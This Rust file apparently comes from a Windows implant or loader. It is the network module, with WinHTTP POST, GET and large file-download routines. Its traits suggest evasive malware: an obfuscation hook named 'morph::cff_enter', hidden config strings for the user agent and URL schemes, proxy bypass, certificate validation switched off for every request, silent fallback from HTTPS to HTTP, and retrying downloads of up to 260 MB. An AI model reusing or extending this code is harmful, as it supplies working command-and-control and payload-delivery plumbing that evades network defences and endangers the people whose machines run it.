use std::sync::Mutex;

use windows_sys::Win32::Foundation::{CloseHandle, GENERIC_WRITE, INVALID_HANDLE_VALUE};
use windows_sys::Win32::Networking::WinHttp::*;
use windows_sys::Win32::Storage::FileSystem::{
    CreateFileW, DeleteFileW, FlushFileBuffers, WriteFile, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL,
    FILE_SHARE_READ,
};

use crate::cfg;
use crate::sync::heartbeat_tick;
use crate::util::{parse_http_url, wide};

struct Session(*mut core::ffi::c_void);
unsafe impl Send for Session {}

static SESSION: Mutex<Option<Session>> = Mutex::new(None);

fn reset_session() {
    if let Ok(mut g) = SESSION.lock() {
        if let Some(s) = g.take() {
            unsafe { WinHttpCloseHandle(s.0) };
        }
    }
}

fn session() -> Option<*mut core::ffi::c_void> {
    let mut g = SESSION.lock().ok()?;
    if g.is_none() {
        let ua = wide(&cfg::hid_ua());
        unsafe {
            let h = WinHttpOpen(ua.as_ptr(), WINHTTP_ACCESS_TYPE_NO_PROXY, std::ptr::null(), std::ptr::null(), 0);
            if h.is_null() {
                return None;
            }
            WinHttpSetTimeouts(h, 10000, 10000, 20000, 20000);
            let proto = WINHTTP_FLAG_SECURE_PROTOCOL_TLS1
                | WINHTTP_FLAG_SECURE_PROTOCOL_TLS1_1
                | WINHTTP_FLAG_SECURE_PROTOCOL_TLS1_2
                | 0x0000_2000;
            WinHttpSetOption(
                h,
                WINHTTP_OPTION_SECURE_PROTOCOLS,
                &proto as *const _ as *const _,
                core::mem::size_of_val(&proto) as u32,
            );
            *g = Some(Session(h));
        }
    }
    g.as_ref().map(|s| s.0)
}

fn url_from_parts(https: bool, host: &str, port: u16, path: &str) -> String {
    let mut out = if https { cfg::hid_https() } else { cfg::hid_http() };
    out.push_str(host);
    let def = if https { 443 } else { 80 };
    if port != 0 && port != def {
        out.push(':');
        out.push_str(&port.to_string());
    }
    out.push_str(if path.is_empty() { "/" } else { path });
    out
}

fn post_once(url: &str, headers: &str, body: &[u8]) -> Option<(u32, Vec<u8>)> {
    crate::morph::cff_enter();
    let (https, host, port, path) = parse_http_url(url)?;
    let sess = session()?;
    let whost = wide(&host);
    let wpath = wide(&path);
    let wmethod = wide("POST");
    let whdr = wide(headers);
    unsafe {
        let connect = WinHttpConnect(sess, whost.as_ptr(), port, 0);
        if connect.is_null() {
            return None;
        }
        let flags = if https { WINHTTP_FLAG_SECURE } else { 0 };
        let req = WinHttpOpenRequest(
            connect,
            wmethod.as_ptr(),
            wpath.as_ptr(),
            std::ptr::null(),
            std::ptr::null(),
            std::ptr::null(),
            flags,
        );
        if req.is_null() {
            WinHttpCloseHandle(connect);
            return None;
        }
        if https {
            let sec = SECURITY_FLAG_IGNORE_UNKNOWN_CA
                | SECURITY_FLAG_IGNORE_CERT_DATE_INVALID
                | SECURITY_FLAG_IGNORE_CERT_CN_INVALID
                | SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
            WinHttpSetOption(
                req,
                WINHTTP_OPTION_SECURITY_FLAGS,
                &sec as *const _ as *const _,
                core::mem::size_of_val(&sec) as u32,
            );
        }
        if headers.to_ascii_lowercase().contains("application/json") {
            WinHttpSetTimeouts(req, 3500, 3500, 5000, 5000);
        } else if body.len() >= 2 && body[0] == b'M' && body[1] == b' ' {
            WinHttpSetTimeouts(req, 30000, 30000, 180000, 180000);
        }
        let ok = WinHttpSendRequest(
            req,
            whdr.as_ptr(),
            u32::MAX,
            if body.is_empty() { std::ptr::null() } else { body.as_ptr() as *const _ },
            body.len() as u32,
            body.len() as u32,
            0,
        );
        if ok == 0 || WinHttpReceiveResponse(req, std::ptr::null_mut()) == 0 {
            WinHttpCloseHandle(req);
            WinHttpCloseHandle(connect);
            return None;
        }
        let mut status = 0u32;
        let mut status_sz = core::mem::size_of::<u32>() as u32;
        WinHttpQueryHeaders(
            req,
            WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
            std::ptr::null(),
            &mut status as *mut _ as *mut _,
            &mut status_sz,
            std::ptr::null_mut(),
        );
        let mut resp = Vec::new();
        let mut chunk = [0u8; 16384];
        loop {
            let mut avail = 0u32;
            if WinHttpQueryDataAvailable(req, &mut avail) == 0 {
                break;
            }
            if avail == 0 {
                let mut read = 0u32;
                if WinHttpReadData(req, chunk.as_mut_ptr() as *mut _, chunk.len() as u32, &mut read) == 0 || read == 0 {
                    break;
                }
                resp.extend_from_slice(&chunk[..read as usize]);
                continue;
            }
            while avail > 0 {
                let take = avail.min(chunk.len() as u32);
                let mut read = 0u32;
                if WinHttpReadData(req, chunk.as_mut_ptr() as *mut _, take, &mut read) == 0 || read == 0 {
                    break;
                }
                resp.extend_from_slice(&chunk[..read as usize]);
                avail -= read;
                if resp.len() > 2 * 1024 * 1024 {
                    break;
                }
            }
            if resp.len() > 2 * 1024 * 1024 {
                break;
            }
        }
        WinHttpCloseHandle(req);
        WinHttpCloseHandle(connect);
        Some((status, resp))
    }
}

fn post(url: &str, headers: &str, body: &[u8]) -> Option<Vec<u8>> {
    if let Some((st, r)) = post_once(url, headers, body) {
        if (200..300).contains(&st) {
            return Some(r);
        }
    }
    reset_session();
    if let Some((st, r)) = post_once(url, headers, body) {
        if (200..300).contains(&st) {
            return Some(r);
        }
    }
    let (https, host, _port, path) = parse_http_url(url)?;
    if !https {
        return None;
    }
    let fb = url_from_parts(false, &host, 80, &path);
    post_once(&fb, headers, body).and_then(|(st, r)| ((200..300).contains(&st)).then_some(r))
}

pub fn post_form(url: &str, body: &str) -> Option<String> {
    post(url, &cfg::hid_form(), body.as_bytes()).map(|b| String::from_utf8_lossy(&b).into_owned())
}

pub fn post_raw(url: &str, content_type: &str, body: &[u8]) -> Option<Vec<u8>> {
    let hdr = format!("Content-Type: {content_type}\r\n");
    post(url, &hdr, body)
}

fn get_once(url: &str, max_bytes: usize) -> Option<Vec<u8>> {
    let (https, host, port, path) = parse_http_url(url)?;
    let sess = session()?;
    let whost = wide(&host);
    let wpath = wide(&path);
    let wmethod = wide("GET");
    unsafe {
        let connect = WinHttpConnect(sess, whost.as_ptr(), port, 0);
        if connect.is_null() {
            return None;
        }
        let flags = if https { WINHTTP_FLAG_SECURE } else { 0 };
        let req = WinHttpOpenRequest(
            connect,
            wmethod.as_ptr(),
            wpath.as_ptr(),
            std::ptr::null(),
            std::ptr::null(),
            std::ptr::null(),
            flags,
        );
        if req.is_null() {
            WinHttpCloseHandle(connect);
            return None;
        }
        if https {
            let sec = SECURITY_FLAG_IGNORE_UNKNOWN_CA
                | SECURITY_FLAG_IGNORE_CERT_DATE_INVALID
                | SECURITY_FLAG_IGNORE_CERT_CN_INVALID
                | SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
            WinHttpSetOption(
                req,
                WINHTTP_OPTION_SECURITY_FLAGS,
                &sec as *const _ as *const _,
                core::mem::size_of_val(&sec) as u32,
            );
        }
        if WinHttpSendRequest(req, std::ptr::null(), 0, std::ptr::null(), 0, 0, 0) == 0
            || WinHttpReceiveResponse(req, std::ptr::null_mut()) == 0
        {
            WinHttpCloseHandle(req);
            WinHttpCloseHandle(connect);
            return None;
        }
        let mut status = 0u32;
        let mut status_sz = core::mem::size_of::<u32>() as u32;
        WinHttpQueryHeaders(
            req,
            WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
            std::ptr::null(),
            &mut status as *mut _ as *mut _,
            &mut status_sz,
            std::ptr::null_mut(),
        );
        let mut bin = Vec::new();
        let mut chunk = [0u8; 16384];
        loop {
            heartbeat_tick();
            let mut avail = 0u32;
            if WinHttpQueryDataAvailable(req, &mut avail) == 0 {
                break;
            }
            if avail == 0 {
                let mut read = 0u32;
                if WinHttpReadData(req, chunk.as_mut_ptr() as *mut _, chunk.len() as u32, &mut read) == 0 || read == 0 {
                    break;
                }
                bin.extend_from_slice(&chunk[..read as usize]);
                if bin.len() > max_bytes {
                    break;
                }
                continue;
            }
            while avail > 0 {
                let take = avail.min(chunk.len() as u32);
                let mut read = 0u32;
                if WinHttpReadData(req, chunk.as_mut_ptr() as *mut _, take, &mut read) == 0 || read == 0 {
                    break;
                }
                bin.extend_from_slice(&chunk[..read as usize]);
                avail -= read;
                if bin.len() > max_bytes {
                    break;
                }
            }
            if bin.len() > max_bytes {
                break;
            }
        }
        WinHttpCloseHandle(req);
        WinHttpCloseHandle(connect);
        if (200..300).contains(&status) && !bin.is_empty() && bin.len() <= max_bytes {
            Some(bin)
        } else {
            None
        }
    }
}

pub fn get_bin_max(url: &str, max_bytes: usize) -> Option<Vec<u8>> {
    let max_bytes = max_bytes.max(64);
    if let Some(b) = get_once(url, max_bytes) {
        return Some(b);
    }
    let (https, host, _port, path) = parse_http_url(url)?;
    if !https {
        return None;
    }
    get_once(&url_from_parts(false, &host, 80, &path), max_bytes)
}

pub fn get_bin(url: &str) -> Option<Vec<u8>> {
    get_bin_max(url, 80 * 1024 * 1024)
}

fn download_once(url: &str, dest: &str, max_bytes: usize) -> bool {
    let Some((https, host, port, path)) = parse_http_url(url) else {
        return false;
    };
    let Some(sess) = session() else {
        return false;
    };
    let whost = wide(&host);
    let wpath = wide(&path);
    let wmethod = wide("GET");
    let wdest = wide(dest);
    unsafe {
        let connect = WinHttpConnect(sess, whost.as_ptr(), port, 0);
        if connect.is_null() {
            return false;
        }
        let flags = if https { WINHTTP_FLAG_SECURE } else { 0 };
        let req = WinHttpOpenRequest(
            connect,
            wmethod.as_ptr(),
            wpath.as_ptr(),
            std::ptr::null(),
            std::ptr::null(),
            std::ptr::null(),
            flags,
        );
        if req.is_null() {
            WinHttpCloseHandle(connect);
            return false;
        }
        if https {
            let sec = SECURITY_FLAG_IGNORE_UNKNOWN_CA
                | SECURITY_FLAG_IGNORE_CERT_DATE_INVALID
                | SECURITY_FLAG_IGNORE_CERT_CN_INVALID
                | SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
            WinHttpSetOption(
                req,
                WINHTTP_OPTION_SECURITY_FLAGS,
                &sec as *const _ as *const _,
                core::mem::size_of_val(&sec) as u32,
            );
        }
        if WinHttpSendRequest(req, std::ptr::null(), 0, std::ptr::null(), 0, 0, 0) == 0
            || WinHttpReceiveResponse(req, std::ptr::null_mut()) == 0
        {
            WinHttpCloseHandle(req);
            WinHttpCloseHandle(connect);
            return false;
        }
        let mut status = 0u32;
        let mut status_sz = core::mem::size_of::<u32>() as u32;
        WinHttpQueryHeaders(
            req,
            WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
            std::ptr::null(),
            &mut status as *mut _ as *mut _,
            &mut status_sz,
            std::ptr::null_mut(),
        );
        if !(200..300).contains(&status) {
            WinHttpCloseHandle(req);
            WinHttpCloseHandle(connect);
            return false;
        }
        let hf = CreateFileW(
            wdest.as_ptr(),
            GENERIC_WRITE,
            FILE_SHARE_READ,
            std::ptr::null(),
            CREATE_ALWAYS,
            FILE_ATTRIBUTE_NORMAL,
            std::ptr::null_mut(),
        );
        if hf == INVALID_HANDLE_VALUE {
            WinHttpCloseHandle(req);
            WinHttpCloseHandle(connect);
            return false;
        }
        let mut chunk = [0u8; 65536];
        let mut total = 0usize;
        let mut good = true;
        loop {
            heartbeat_tick();
            let mut avail = 0u32;
            if WinHttpQueryDataAvailable(req, &mut avail) == 0 {
                good = false;
                break;
            }
            if avail == 0 {
                let mut read = 0u32;
                if WinHttpReadData(req, chunk.as_mut_ptr() as *mut _, chunk.len() as u32, &mut read) == 0 || read == 0 {
                    break;
                }
                let mut written = 0u32;
                if WriteFile(hf, chunk.as_ptr() as *const _, read, &mut written, std::ptr::null_mut()) == 0
                    || written != read
                {
                    good = false;
                    break;
                }
                total += read as usize;
                if total > max_bytes {
                    good = false;
                    break;
                }
                continue;
            }
            while avail > 0 {
                heartbeat_tick();
                let take = avail.min(chunk.len() as u32);
                let mut read = 0u32;
                if WinHttpReadData(req, chunk.as_mut_ptr() as *mut _, take, &mut read) == 0 || read == 0 {
                    good = false;
                    break;
                }
                let mut written = 0u32;
                if WriteFile(hf, chunk.as_ptr() as *const _, read, &mut written, std::ptr::null_mut()) == 0
                    || written != read
                {
                    good = false;
                    break;
                }
                total += read as usize;
                avail -= read;
                if total > max_bytes {
                    good = false;
                    break;
                }
            }
            if !good {
                break;
            }
        }
        FlushFileBuffers(hf);
        CloseHandle(hf);
        WinHttpCloseHandle(req);
        WinHttpCloseHandle(connect);
        if !good || total < 64 {
            DeleteFileW(wdest.as_ptr());
            return false;
        }
        true
    }
}

pub fn download_file(url: &str, dest: &str) -> bool {
    let max_bytes = 260 * 1024 * 1024;
    for attempt in 0..4 {
        heartbeat_tick();
        if download_once(url, dest, max_bytes) {
            return true;
        }
        let wdest = wide(dest);
        unsafe { DeleteFileW(wdest.as_ptr()) };
        if let Some((true, host, _, path)) = parse_http_url(url) {
            let fb = url_from_parts(false, &host, 80, &path);
            if download_once(&fb, dest, max_bytes) {
                return true;
            }
            unsafe { DeleteFileW(wdest.as_ptr()) };
        }
        crate::sleep_ms(800 + attempt * 400);
    }
    false
}
